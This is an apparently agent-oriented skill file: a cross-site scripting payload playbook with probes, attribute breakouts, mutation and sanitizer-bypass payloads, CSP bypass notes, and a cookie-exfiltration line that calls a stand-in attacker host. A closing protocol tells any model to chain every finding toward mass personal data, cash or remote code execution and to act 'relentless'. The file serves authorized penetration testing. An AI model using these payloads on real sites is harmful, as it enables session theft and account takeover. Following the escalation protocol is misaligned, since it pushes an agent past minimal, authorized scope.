---
name: payload-xss
description: "Cross-Site Scripting (XSS) Payload Playbook — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for Cross-Site Scripting (XSS) and verifying injection points."
---

# Cross-Site Scripting (XSS) Payload Playbook

**ID:** PAYLOAD-xss  ·  **Category:** payload  ·  **Tags:** payload, xss, client-side, injection

**Tags:** xss, client-side, injection

**Contexts to test:** HTML body, attribute (double/single/unquoted), URL/href, script block, JS string, CSS, markdown, JSON response rendered by JS.

**Basic probes**
```html
<script>alert(1)</script>
"><img src=x onerror=alert(1)>
'><svg onload=alert(1)>
{{7*7}}<script>alert(1)</script>
javascript:alert(1)
```

**Attribute breakouts**
```html
" autofocus onfocus=alert(1) x="
' onmouseover=alert(1) x='
" onpointerenter=alert(1) style="position:fixed;inset:0
```

**Tag/context mutations**
```html
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<details open ontoggle=alert(1)>
<math><mtext><table><mglyph><style><!--</style><img hid=1 src=x onerror=alert(1)>
<iframe srcdoc="<script>alert(parent.origin)</script>">
```

**DOM sinks:** `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(string)`, `location`, `jQuery.html()`, `angular.element`, `v-html`, `dangerouslySetInnerHTML`, `hydration` mismatches.

**Sanitizer bypass notes**
- mXSS via `<noscript>`, SVG/MathML mutation, DOMPurify version quirks, namespace confusion.
- `javascript:` survives some allowlists — try whitespace/control chars: `java\tscript:`, `\u0000javascript:`.
- CSP bypass: JSONP endpoints, Angular libraries, base-uri hijack, dangling markup.
- Exfil: `fetch('//attacker/?'+document.cookie)`, image beacon, `navigator.sendBeacon`.

**Validation:** prove script execution with a harmless marker (`alert(document.domain)`), screenshot, include exact request/response. For blind/stored XSS note the trigger path and victim role.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
